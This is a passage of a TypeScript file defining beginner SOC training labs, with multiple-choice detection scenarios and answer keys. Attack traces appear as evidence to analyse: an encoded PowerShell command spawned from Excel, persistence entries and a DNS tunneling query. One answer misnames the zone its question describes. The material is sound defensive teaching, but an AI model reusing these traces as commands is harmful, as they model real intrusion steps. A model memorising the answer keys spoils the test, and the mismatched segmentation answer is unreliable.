    difficulty: 'beginner',
    duration: 25,
    objectives: [
      'Build a security-focused asset inventory',
      'Categorize assets by criticality',
      'Identify unmanaged/shadow IT devices',
      'Understand the security risk of unknown assets'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['assets', 'inventory', 'shadow-it', 'management'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'You Can\'t Protect What You Don\'t Know',
        instruction: 'Asset inventory is the FIRST step in security. If a device exists on your network and isn\'t in your inventory:\n\n• No patches applied\n• No EDR installed\n• No monitoring\n• No access control\n• Perfect attacker entry point\n\nShadow IT — unauthorized devices and services — is a top risk for enterprises.',
        learningOutcome: 'Understand why asset inventory is foundational to security',
        terminalOutput: [
          '[ASSET] TechCorp Network Scan Results',
          '[ASSET] Known devices: 312',
          '[ASSET] Unknown devices detected: 7',
          '[ASSET] Unmanaged devices: CRITICAL RISK'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Categorize These Assets',
        instruction: 'Network scan found a new device:\n\nIP: 10.0.5.99\nMAC: Unknown vendor\nHostname: Not registered\nOS: Linux (version unknown)\nOpen ports: 22 (SSH), 8080 (HTTP)\nEDR Agent: Not installed\nLast patch: Unknown\n\nWhat is the risk level?',
        validation: {
          type: 'select',
          options: [
            { id: 'critical', label: 'CRITICAL — Unmanaged, unknown, no EDR, open ports', isCorrect: true },
            { id: 'medium', label: 'MEDIUM — It\'s just one device', isCorrect: false },
            { id: 'low', label: 'LOW — Linux servers are generally secure', isCorrect: false },
            { id: 'info', label: 'INFO — Log it and move on', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! An unknown, unmanaged device with no EDR is a critical blind spot. Could be an attacker\'s foothold.',
            incorrect: 'Unknown + unmanaged + no security tools = critical risk. One unmonitored device can compromise the entire network.'
          }
        },
        learningOutcome: 'Assess risk of unmanaged network devices',
        consequence: {
          correct: { message: 'Shadow IT identified and flagged', terminalOutput: ['[ALERT] Shadow IT device: 10.0.5.99', '[ACTION] Isolate and investigate immediately'] },
          incorrect: { message: 'Unmanaged device remains a blind spot', riskScoreChange: 15 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Criticality Classification',
        instruction: 'Classify these servers by criticality (HIGH, MEDIUM, LOW):\n\nWhich server has the HIGHEST criticality?',
        validation: {
          type: 'select',
          options: [
            { id: 'dc', label: 'Domain Controller — Manages all authentication', isCorrect: true },
            { id: 'print', label: 'Print Server — Used daily by all employees', isCorrect: false },
            { id: 'dev', label: 'Dev/Test Server — Development team only', isCorrect: false },
            { id: 'file', label: 'File Server — Document storage', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Domain Controllers are the keys to the kingdom. Compromise DC = compromise entire domain.',
            incorrect: 'Consider impact of compromise. Which server controls access to everything else?'
          }
        },
        learningOutcome: 'Assign criticality based on security impact'
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'Asset Inventory Complete',
        instruction: 'Asset management fundamentals:\n\n✓ Unknown assets = unprotected assets\n✓ Shadow IT creates critical blind spots\n✓ Domain Controllers are highest criticality\n✓ Every asset needs EDR, patching, and monitoring\n✓ Regular scans catch unauthorized devices\n\nYour SOC is only as strong as your asset visibility.',
        learningOutcome: 'Build security-focused asset inventories',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Asset Inventory',
          '[LAB] Shadow IT devices found: 1',
          '[LAB] Achievement: Asset Hunter 🔍',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: TEST — Endpoint Investigation (Independent)
  {
    id: 'lab-m2-endpoint-test',
    title: 'TEST: Endpoint Investigation — No Guidance',
    description: 'INDEPENDENT TEST. A workstation shows suspicious behavior. Investigate processes, persistence, and user accounts. No hints provided.',
    moduleId: 2,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Independently investigate a suspicious endpoint',
      'Identify malicious processes and persistence',
      'Determine scope of compromise'
    ],
    prerequisites: ['Module 2 Labs 1-3'],
    passingScore: 75,
    tags: ['test', 'independent', 'endpoint', 'investigation'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Suspicious Endpoint Report',
        instruction: 'EDR alert: WORKSTATION-033 showing unusual behavior.\n\nProcess tree:\n• explorer.exe\n  └─ excel.exe\n      └─ cmd.exe\n          └─ powershell.exe -enc YwB1AHIAbAA...\n              └─ svchost.exe (PID 4471, path: C:\\Users\\Public\\svchost.exe)\n\nWhat is the PRIMARY concern?',
        validation: {
          type: 'select',
          options: [
            { id: 'chain', label: 'Excel spawning cmd/powershell with encoded commands — malicious macro execution', isCorrect: true },
            { id: 'svchost', label: 'svchost.exe running — normal system process', isCorrect: false },
            { id: 'excel', label: 'Excel is open — user is working normally', isCorrect: false },
            { id: 'powershell', label: 'PowerShell is running — IT admin activity', isCorrect: false }
          ],
          feedback: {
            correct: 'Excel → cmd → encoded PowerShell is a textbook macro-based malware delivery chain.',
            incorrect: 'Follow the parent-child chain. Does Excel normally spawn command prompts?'
          }
        },
        learningOutcome: 'Identify malicious process chains independently',
        consequence: {
          correct: { message: 'Attack chain identified', terminalOutput: ['[EDR] Macro-based attack confirmed'] },
          incorrect: { message: 'Attack chain missed', alertsChange: 2, riskScoreChange: 15 }
        },
        timeLimit: 60
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Check for Persistence',
        instruction: 'Further investigation reveals:\n\n• Registry: HKLM\\...\\Run\\WindowsDefenderUpdate → C:\\Users\\Public\\svchost.exe\n• Scheduled Task: "SystemHealthCheck" runs C:\\Users\\Public\\svchost.exe every 15 min\n• New user account: admin$ (created 30 minutes ago)\n\nHow many persistence mechanisms are active?',
        validation: {
          type: 'select',
          options: [
            { id: 'three', label: 'THREE — Registry Run key, Scheduled Task, and backdoor user account', isCorrect: true },
            { id: 'two', label: 'TWO — Registry and Scheduled Task only', isCorrect: false },
            { id: 'one', label: 'ONE — The Registry entry only', isCorrect: false },
            { id: 'four', label: 'FOUR — Including the malware itself', isCorrect: false }
          ],
          feedback: {
            correct: 'All three are persistence mechanisms. Attackers layer multiple methods so removing one doesn\'t stop them.',
            incorrect: 'Count ALL ways the attacker maintains access: Registry autorun + scheduled execution + hidden user account.'
          }
        },
        learningOutcome: 'Identify multiple layered persistence mechanisms',
        consequence: {
          correct: { message: 'All persistence mechanisms catalogued', terminalOutput: ['[IR] 3 persistence mechanisms identified', '[IR] Remediation plan: Remove ALL three'] },
          incorrect: { message: 'Incomplete persistence removal — attacker returns', riskScoreChange: 12 }
        },
        timeLimit: 60
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Scope Assessment',
        instruction: 'Network connections from WORKSTATION-033:\n\n• 185.220.101.45:443 (C2 server — 200MB transferred)\n• 10.0.1.50:445 (FILE-SERVER-01 — SMB connection)\n• 10.0.1.55:3389 (DC-01 — RDP attempt, FAILED)\n\nWhat does this tell you about the attack scope?',
        validation: {
          type: 'select',
          options: [
            { id: 'lateral', label: 'Attacker exfiltrated data and attempted lateral movement to DC', isCorrect: true },
            { id: 'contained', label: 'Attack is contained to one workstation', isCorrect: false },
            { id: 'normal', label: 'Normal business network activity', isCorrect: false },
            { id: 'failed', label: 'Attack failed — RDP attempt was blocked', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. C2 with 200MB out = data exfiltration. SMB to file server = possible lateral access. RDP to DC = privilege escalation attempt.',
            incorrect: 'Connections to C2 + internal servers = active attacker. The RDP failure to DC means they tried but failed — escalation still attempted.'
          }
        },
        learningOutcome: 'Assess attack scope from network connections',
        consequence: {
          correct: { message: 'Full scope identified', terminalOutput: ['[SCOPE] Data exfiltration: 200MB to C2', '[SCOPE] Lateral movement: File server accessed', '[SCOPE] Privilege escalation: DC targeted (failed)'] },
          incorrect: { message: 'Scope underestimated — file server may be compromised', riskScoreChange: 20 }
        },
        timeLimit: 75
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'TEST COMPLETE',
        instruction: 'Independent endpoint investigation complete.\n\nThis test evaluated:\n✓ Process chain analysis\n✓ Persistence mechanism identification\n✓ Attack scope assessment\n\nIn a real SOC, missing any of these means the attacker wins.',
        learningOutcome: 'Demonstrate independent endpoint investigation capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 2: Computers, Servers & OS',
          '[TEST] No guidance was provided.',
          '[TEST] Achievement: Endpoint Investigator 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];

// ============================================================
// MODULE 3: Networking (SOC View) — 4 additional labs
// ============================================================

export const module3AdditionalLabs: LabDefinition[] = [
  // Lab 2: Protocol Deep Dive (Guided)
  {
    id: 'lab-m3-protocol-analysis',
    title: 'Protocol Analysis — Normal vs Malicious',
    description: 'Analyze DNS, HTTP, and SMB protocols from a security perspective. Distinguish normal protocol usage from attack patterns.',
    moduleId: 3,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Analyze DNS traffic for threats', 'Identify HTTP-based attacks', 'Detect SMB lateral movement'],
    prerequisites: [],
    passingScore: 70,
    tags: ['protocols', 'dns', 'http', 'smb', 'analysis'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Protocols as Attack Channels',
        instruction: 'Attackers abuse LEGITIMATE protocols to hide their activity:\n\n• DNS — Used for tunneling data out (DNS exfiltration)\n• HTTP/HTTPS — C2 communication hides in web traffic\n• SMB — Lateral movement between Windows systems\n• RDP — Remote access for hands-on-keyboard attacks\n\nThe protocol is legitimate. The USAGE is malicious.',
        learningOutcome: 'Understand how attackers abuse legitimate protocols',
        terminalOutput: [
          '[NET] Protocol analysis mode active',
          '[NET] Monitoring: DNS, HTTP, SMB, RDP',
          '[NET] Focus: Abnormal usage patterns'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'DNS Tunneling Detection',
        instruction: 'DNS logs show:\n\n• Query: aGVsbG8gd29ybGQ.evil-domain.com (TXT record)\n• Query length: 187 characters\n• Frequency: 120 queries/minute to same domain\n• Normal DNS query length: 20-60 characters\n\nWhat is happening?',
        validation: {
          type: 'select',
          options: [
            { id: 'tunnel', label: 'DNS tunneling — Data encoded in subdomain queries', isCorrect: true },
            { id: 'normal', label: 'Normal DNS — Long domain names happen', isCorrect: false },
            { id: 'cdn', label: 'CDN lookup — Content delivery queries', isCorrect: false },
            { id: 'error', label: 'DNS misconfiguration — Retry loop', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Base64-encoded subdomains + excessive length + high frequency = DNS tunneling for data exfiltration.',
            incorrect: 'Normal DNS queries are 20-60 chars. 187-char queries with encoded data at 120/min is data exfiltration via DNS.'
          }
        },
        learningOutcome: 'Detect DNS tunneling patterns',
        consequence: {
          correct: { message: 'DNS exfiltration detected', terminalOutput: ['[DNS] Tunneling detected: evil-domain.com', '[DNS] Data rate: ~2KB/min via DNS'] },
          incorrect: { message: 'Data exfiltration continues via DNS', riskScoreChange: 10 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'HTTP Beacon Detection',
        instruction: 'Proxy logs show WORKSTATION-015 making connections:\n\n• https://cdn-static.legit-update.com/check — Every 60 seconds (±5s jitter)\n• Response size: 0-50 bytes (commands)\n• Occasional response: 2-5KB (payload download)\n• User-Agent: Mozilla/5.0 (standard browser)\n\nNormal web browsing or C2?',
        validation: {
          type: 'select',
          options: [
            { id: 'c2', label: 'C2 beacon — Regular interval with jitter is classic beacon behavior', isCorrect: true },
            { id: 'update', label: 'Software update check — Legitimate application behavior', isCorrect: false },
            { id: 'browsing', label: 'Normal browsing — User has tab open', isCorrect: false },
            { id: 'monitoring', label: 'IT monitoring agent — Health check', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Fixed interval + jitter + small responses + occasional larger payloads = C2 beacon pattern. The jitter makes it harder to detect.',
            incorrect: 'Regular intervals with small jitter is how C2 frameworks (Cobalt Strike, etc.) communicate. Humans don\'t browse at exactly 60-second intervals.'
          }
        },
        learningOutcome: 'Identify HTTP-based C2 beacon patterns',
        consequence: {
          correct: { message: 'C2 beacon identified', terminalOutput: ['[PROXY] C2 beacon: cdn-static.legit-update.com', '[PROXY] Interval: 60s ±5s jitter', '[PROXY] Pattern: Cobalt Strike-like'] },
          incorrect: { message: 'C2 beacon undetected — attacker maintains access', riskScoreChange: 12, alertsChange: 1 }
        },
        timeLimit: 90
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'SMB Lateral Movement',
        instruction: 'Network monitor shows:\n\n• WORKSTATION-015 → FILE-SERVER (10.0.1.50) — SMB (port 445)\n  Access: C$, ADMIN$ shares\n  Files accessed: 47 files in 2 minutes\n  Time: 02:30 AM\n\nUser john.doe normally works 9 AM - 6 PM.\n\nAssessment?',
        validation: {
          type: 'select',
          options: [
            { id: 'lateral', label: 'Lateral movement — Admin shares at 2:30 AM with mass file access', isCorrect: true },
            { id: 'backup', label: 'Backup job — Automated file copy', isCorrect: false },
            { id: 'remote', label: 'Remote work — Employee working late', isCorrect: false },
            { id: 'audit', label: 'IT audit — Scanning file permissions', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Admin shares (C$, ADMIN$) at 2:30 AM + rapid file access = attacker moving laterally using stolen credentials.',
            incorrect: 'C$ and ADMIN$ are administrative shares. Combined with off-hours activity and mass file access, this is lateral movement.'
          }
        },
        learningOutcome: 'Detect SMB-based lateral movement',
        consequence: {
          correct: { message: 'Lateral movement detected', terminalOutput: ['[SMB] Lateral movement: WORKSTATION-015 → FILE-SERVER', '[SMB] Admin shares accessed with john.doe credentials'] },
          incorrect: { message: 'Lateral movement undetected', alertsChange: 2, riskScoreChange: 15 }
        },
        timeLimit: 75
      },
      {
        id: 4,
        phase: 'takeaway',
        title: 'Protocol Analysis Complete',
        instruction: 'Protocol attack detection skills:\n\n✓ DNS tunneling: Long queries, encoded data, high frequency\n✓ HTTP C2: Regular intervals, jitter, small responses\n✓ SMB lateral movement: Admin shares, off-hours, mass access\n\nProtocols are tools. Attackers use them. You must see through them.',
        learningOutcome: 'Detect attacks hiding in legitimate protocol traffic',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Protocol Analysis',
          '[LAB] Attack patterns detected: 3',
          '[LAB] Achievement: Protocol Analyst 📡',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 3: Firewall Log Analysis (Guided)
  {
    id: 'lab-m3-firewall-logs',
    title: 'Firewall Log Analysis — Allow, Deny, Investigate',
    description: 'Read firewall logs, identify blocked attacks, and find allowed traffic that should have been blocked.',
    moduleId: 3,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Read firewall log entries', 'Identify port scan patterns', 'Detect allowed malicious traffic'],
    prerequisites: [],
    passingScore: 70,
    tags: ['firewall', 'logs', 'rules', 'analysis'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Firewall Logs Tell Stories',
        instruction: 'Firewall logs record every connection attempt — allowed AND denied.\n\n• ALLOW = traffic passed through\n• DENY = traffic blocked by rule\n• DROP = traffic silently discarded\n\nAttackers probe firewalls to find what\'s allowed. A single misconfigured rule can be the entry point.',
        learningOutcome: 'Understand firewall log actions and their significance',
        terminalOutput: [
          '[FW] Firewall log analysis mode',
          '[FW] Last 24 hours: 1.2M entries',
          '[FW] ALLOW: 1,150,000 | DENY: 48,000 | DROP: 2,000'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Detect the Port Scan',
        instruction: 'Firewall denied connections from 203.0.113.50:\n\n• 14:00:01 DENY 203.0.113.50 → 10.0.1.10:21 (FTP)\n• 14:00:01 DENY 203.0.113.50 → 10.0.1.10:22 (SSH)\n• 14:00:01 DENY 203.0.113.50 → 10.0.1.10:23 (Telnet)\n• 14:00:02 DENY 203.0.113.50 → 10.0.1.10:80 (HTTP)\n• 14:00:02 DENY 203.0.113.50 → 10.0.1.10:443 (HTTPS)\n• 14:00:02 DENY 203.0.113.50 → 10.0.1.10:3389 (RDP)\n\nWhat is this?',
        validation: {
          type: 'select',
          options: [
            { id: 'scan', label: 'Port scan — Attacker probing for open services', isCorrect: true },
            { id: 'normal', label: 'Normal traffic — Multiple service connections', isCorrect: false },
            { id: 'health', label: 'Health check — Monitoring service', isCorrect: false },
            { id: 'error', label: 'Misconfiguration — Firewall blocking legitimate traffic', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Sequential port attempts from one IP in 2 seconds = port scan. Reconnaissance phase of an attack.',
            incorrect: 'Multiple ports, same source, sub-second timing = automated port scan, not human behavior.'
          }
        },
        learningOutcome: 'Identify port scans in firewall logs',
        consequence: {
          correct: { message: 'Port scan detected and logged', terminalOutput: ['[FW] Port scan: 203.0.113.50 scanning 10.0.1.10', '[FW] Ports probed: 21,22,23,80,443,3389'] },
          incorrect: { message: 'Reconnaissance missed', riskScoreChange: 5 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Find the Allowed Threat',
        instruction: 'Among thousands of ALLOW entries, one stands out:\n\n• ALLOW 10.0.2.15 → 185.220.101.45:443 HTTPS 50MB\n  Source: WORKSTATION-033 (john.doe)\n  Time: 02:45 AM\n  Destination: Known C2 infrastructure\n\nFirewall ALLOWED this traffic. Why is this dangerous?',
        validation: {
          type: 'select',
          options: [
            { id: 'c2', label: 'Outbound C2 to known malicious IP was allowed — firewall rule gap', isCorrect: true },
            { id: 'https', label: 'HTTPS is encrypted — firewall can\'t inspect it', isCorrect: false },
            { id: 'allowed', label: 'If it was allowed, the firewall team approved it', isCorrect: false },
            { id: 'user', label: 'User was probably working from home', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The firewall allowed outbound HTTPS to a known C2 server. This means the threat intelligence feed wasn\'t integrated, or the rule set has gaps.',
            incorrect: 'A known malicious IP should be blocked. The fact it was ALLOWED means the firewall rules need updating.'
          }
        },
        learningOutcome: 'Identify dangerous allowed traffic in firewall logs',
        consequence: {
          correct: { message: 'Rule gap identified', terminalOutput: ['[FW] RULE GAP: 185.220.101.45 not in blocklist', '[FW] 50MB exfiltrated before detection'] },
          incorrect: { message: 'C2 traffic continues unblocked', riskScoreChange: 15, alertsChange: 1 }
        }
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'Firewall Analysis Complete',
        instruction: 'Firewall log skills:\n\n✓ Port scans: Sequential ports, same source, rapid timing\n✓ DENY is good — but check what\'s being ALLOWED\n✓ Known-bad IPs in ALLOW logs = rule gap\n✓ Off-hours + large transfers + external = investigate\n\nFirewalls block what they\'re told to. They can\'t block what they don\'t know about.',
        learningOutcome: 'Analyze firewall logs for threats and rule gaps',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Firewall Log Analysis',
          '[LAB] Achievement: Firewall Analyst 🧱',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: Network Segmentation (Guided)
  {
    id: 'lab-m3-segmentation',
    title: 'Network Segmentation — Contain the Blast Radius',
    description: 'Understand how network segmentation limits attack spread. Design zones and evaluate segmentation failures.',
    moduleId: 3,
    difficulty: 'beginner',
    duration: 25,
    objectives: ['Understand network zones', 'Evaluate segmentation effectiveness', 'Identify segmentation failures'],
    prerequisites: [],
    passingScore: 70,
    tags: ['segmentation', 'zones', 'containment', 'architecture'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Why Segment Networks?',
        instruction: 'Without segmentation, one compromised machine can reach EVERY other machine. Segmentation creates zones:\n\n• DMZ — Internet-facing servers (web, email gateway)\n• USER ZONE — Employee workstations\n• SERVER ZONE — Internal servers (no direct internet)\n• RESTRICTED ZONE — Critical systems (DC, database, SCADA)\n\nFirewall rules control traffic between zones.',
        learningOutcome: 'Understand network segmentation zones',
        terminalOutput: [
          '[NET] TechCorp Network Zones',
          '[DMZ] 10.0.0.0/24 — Web servers, mail gateway',
          '[USER] 10.0.1.0/24 — Workstations (250 hosts)',
          '[SRV] 10.0.2.0/24 — App servers, file servers',
          '[RSTR] 10.0.3.0/24 — Domain controllers, database'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Evaluate This Architecture',
        instruction: 'TechCorp\'s network allows:\n\n• USER ZONE → SERVER ZONE (SMB, HTTP) ✓\n• USER ZONE → RESTRICTED ZONE (RDP) ???\n• DMZ → SERVER ZONE (Database port 1433) ???\n\nWhich rule is the MOST dangerous?',
        validation: {
          type: 'select',
          options: [
            { id: 'dmz_db', label: 'DMZ → Restricted Zone database port — Internet-exposed server can reach database', isCorrect: true },
            { id: 'user_rdp', label: 'User Zone → Restricted Zone RDP — Too broad', isCorrect: false },
            { id: 'user_smb', label: 'User Zone → Server Zone SMB — Normal business need', isCorrect: false },
            { id: 'all', label: 'All rules are acceptable', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! DMZ machines face the internet. If compromised, direct database access = total data breach. This connection should go through an API layer.',
            incorrect: 'Think about which connection, if exploited, gives an attacker the most valuable access from the most exposed zone.'
          }
        },
        learningOutcome: 'Identify dangerous cross-zone network rules',
        consequence: {
          correct: { message: 'Dangerous rule identified', terminalOutput: ['[ARCH] DMZ→DB direct connection is critical risk', '[ARCH] Recommendation: API gateway between zones'] },
          incorrect: { message: 'Architecture weakness missed', riskScoreChange: 10 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Segmentation Failure Scenario',
        instruction: 'Scenario: An attacker compromised a web server in the DMZ.\n\nWith GOOD segmentation:\n→ Attacker stuck in DMZ. Cannot reach internal servers.\n\nWith the current rule (DMZ → DB allowed):\n→ Attacker reaches database directly.\n→ 150,000 customer records exposed.\n\nWhat is the correct containment action?',
        validation: {
          type: 'select',
          options: [
            { id: 'isolate_block', label: 'Isolate DMZ web server AND block DMZ→Database rule immediately', isCorrect: true },
            { id: 'isolate', label: 'Isolate only the web server', isCorrect: false },
            { id: 'block', label: 'Block only the firewall rule', isCorrect: false },
            { id: 'monitor', label: 'Monitor the connection for now', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Both actions needed: isolate the compromised server AND fix the rule to prevent reoccurrence.',
            incorrect: 'During active compromise, you need BOTH immediate containment AND rule remediation.'
          }
        },
        learningOutcome: 'Apply segmentation principles during incident response'
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'Segmentation Complete',
        instruction: 'Network segmentation fundamentals:\n\n✓ Zones limit blast radius of breaches\n✓ DMZ should NEVER directly reach database/restricted zones\n✓ Inter-zone rules must follow least privilege\n✓ Flat networks = one compromise = total compromise\n\nSegmentation is your cheapest, most effective security control.',
        learningOutcome: 'Design and evaluate network segmentation',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Network Segmentation',
          '[LAB] Achievement: Network Architect 🏗️',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 5: TEST — Network Threat Detection (Independent)
  {
    id: 'lab-m3-network-test',
    title: 'TEST: Network Threat Detection — No Guidance',
    description: 'INDEPENDENT TEST. Analyze network traffic, identify threats across protocols, and determine attack scope. No hints.',
    moduleId: 3,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Independently detect network-based threats', 'Analyze multi-protocol attack evidence', 'Assess attack scope'],
    prerequisites: ['Module 3 Labs 1-4'],
    passingScore: 75,
    tags: ['test', 'independent', 'network', 'detection'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Anomalous DNS Activity',
        instruction: 'DNS logs (last hour):\n\n• WORKSTATION-022 → 4,500 TXT queries to update-check.xyz\n• Average query length: 200+ characters\n• Normal hourly DNS queries for this host: ~50\n• Domain update-check.xyz registered 3 days ago\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'exfil', label: 'DNS exfiltration — Massive volume, long queries, new domain', isCorrect: true },
            { id: 'normal', label: 'Normal — Software checking for updates', isCorrect: false },
            { id: 'error', label: 'DNS misconfiguration — Query retry loop', isCorrect: false },
            { id: 'cdn', label: 'CDN resolution — Content delivery', isCorrect: false }
          ],
          feedback: {
            correct: '4,500 TXT queries with 200+ char length to a 3-day-old domain = textbook DNS data exfiltration.',
            incorrect: 'Volume 90x normal + long queries + new domain = data exfiltration, not legitimate activity.'
          }
        },
        learningOutcome: 'Detect DNS exfiltration independently',
        consequence: {
          correct: { message: 'DNS exfil detected', terminalOutput: ['[DNS] Exfiltration confirmed: update-check.xyz'] },
          incorrect: { message: 'Data continues to leak via DNS', riskScoreChange: 15 }
        },
        timeLimit: 60
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Suspicious Outbound Connection',
        instruction: 'Firewall log:\n\nALLOW 10.0.1.22 → 91.215.85.10:8443 TCP 150MB\nTime: 03:15 AM\nUser: svc_backup\nDestination reputation: UNKNOWN (first seen)\n\nAssessment?',
        validation: {
          type: 'select',
          options: [
            { id: 'exfil', label: 'Data exfiltration — Service account, off-hours, unknown dest, 150MB', isCorrect: true },
            { id: 'backup', label: 'Backup — Service account doing its job', isCorrect: false },
            { id: 'normal', label: 'Normal — HTTPS traffic on alternate port', isCorrect: false },
            { id: 'update', label: 'Update — Cloud service synchronization', isCorrect: false }
          ],
          feedback: {
            correct: 'Service accounts shouldn\'t connect to unknown external IPs at 3 AM. 150MB to unknown destination = exfiltration.',
            incorrect: 'Legitimate backups go to known destinations. Unknown IP + off-hours + large transfer = investigate immediately.'
          }
        },
        learningOutcome: 'Identify data exfiltration in firewall logs',
        consequence: {
          correct: { message: 'Exfiltration stopped', terminalOutput: ['[FW] Blocking 91.215.85.10', '[FW] 150MB already transferred'] },
          incorrect: { message: 'Exfiltration continues', riskScoreChange: 20, alertsChange: 1 }
        },
        timeLimit: 60
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Internal Lateral Movement',
        instruction: 'Network monitor shows WORKSTATION-022 (same host as DNS alert):\n\n• 10.0.1.22 → 10.0.2.10:445 (SMB) — ADMIN$ share accessed\n• 10.0.1.22 → 10.0.2.11:445 (SMB) — C$ share accessed\n• 10.0.1.22 → 10.0.2.12:3389 (RDP) — Successful connection\n• Time: 03:00-03:30 AM\n\nAll three internal servers are in the SERVER ZONE.\n\nHow many systems are potentially compromised?',
        validation: {
          type: 'select',
          options: [
            { id: 'four', label: 'FOUR — The workstation + all 3 servers it connected to', isCorrect: true },
            { id: 'one', label: 'ONE — Only the original workstation', isCorrect: false },
            { id: 'three', label: 'THREE — Only the servers', isCorrect: false },
            { id: 'unknown', label: 'UNKNOWN — Need more investigation', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Admin share access and successful RDP mean the attacker had credentials. All connected systems are presumed compromised.',
            incorrect: 'The original workstation is compromised AND it accessed admin shares on 3 servers. All 4 systems are in scope.'
          }
        },
        learningOutcome: 'Assess lateral movement scope from network evidence',
        consequence: {
          correct: { message: 'Full scope identified — containment can proceed', terminalOutput: ['[SCOPE] Compromised: WORKSTATION-022 + 3 servers', '[SCOPE] Containment: Isolate all 4 immediately'] },
          incorrect: { message: 'Underestimated scope — compromised servers missed', riskScoreChange: 20 }
        },
        timeLimit: 60
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'TEST COMPLETE',
        instruction: 'Independent network analysis complete.\n\nThis test evaluated:\n✓ DNS exfiltration detection\n✓ Firewall log threat identification\n✓ Lateral movement scope assessment\n\nNetwork evidence tells the complete attack story — if you know how to read it.',
        learningOutcome: 'Demonstrate independent network threat detection capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 3: Networking (SOC View)',
          '[TEST] Achievement: Network Defender 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];

// ============================================================
// MODULE 4: Core Security Fundamentals — 3 additional labs
// ============================================================

export const module4AdditionalLabs: LabDefinition[] = [
  // Lab 2: Risk Assessment Engine (Guided)
  {
    id: 'lab-m4-risk-assessment',
    title: 'Risk Assessment Engine — Quantify, Prioritize, Mitigate',
    description: 'Calculate risk scores for enterprise assets, prioritize remediation, and select appropriate security controls.',
    moduleId: 4,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Calculate risk using likelihood × impact', 'Prioritize risks by score', 'Select appropriate controls'],
    prerequisites: [],
    passingScore: 70,
    tags: ['risk', 'assessment', 'controls', 'prioritization'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Risk = Likelihood × Impact',
        instruction: 'Risk is calculated as:\n\nRISK SCORE = Likelihood of Attack × Business Impact\n\n• Likelihood: How probable? (1-5)\n  1=Rare, 2=Unlikely, 3=Possible, 4=Likely, 5=Almost Certain\n• Impact: How damaging? (1-5)\n  1=Negligible, 2=Minor, 3=Moderate, 4=Major, 5=Catastrophic\n\nRisk Score range: 1-25\n• 1-5 = LOW (accept)\n• 6-12 = MEDIUM (mitigate)\n• 13-25 = HIGH/CRITICAL (immediate action)',
        learningOutcome: 'Understand the risk calculation framework',
        terminalOutput: [
          '[RISK] Risk Assessment Engine v2.0',
          '[RISK] Formula: Likelihood (1-5) × Impact (1-5)',
          '[RISK] Threshold: >12 = CRITICAL action required'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'Assess: Unpatched Web Server',
        instruction: 'Asset: Internet-facing web server, unpatched for 90 days\n\nFactors:\n• Known exploit available (public CVE)\n• Internet-exposed (directly reachable)\n• Hosts customer portal (revenue-critical)\n\nLikelihood of attack? Impact if compromised?',
        validation: {
          type: 'select',
          options: [
            { id: 'critical', label: 'Likelihood: 5 (Almost Certain) × Impact: 5 (Catastrophic) = 25 CRITICAL', isCorrect: true },
            { id: 'high', label: 'Likelihood: 4 × Impact: 4 = 16 HIGH', isCorrect: false },
            { id: 'medium', label: 'Likelihood: 3 × Impact: 3 = 9 MEDIUM', isCorrect: false },
            { id: 'low', label: 'Likelihood: 2 × Impact: 2 = 4 LOW', isCorrect: false }
          ],
          feedback: {
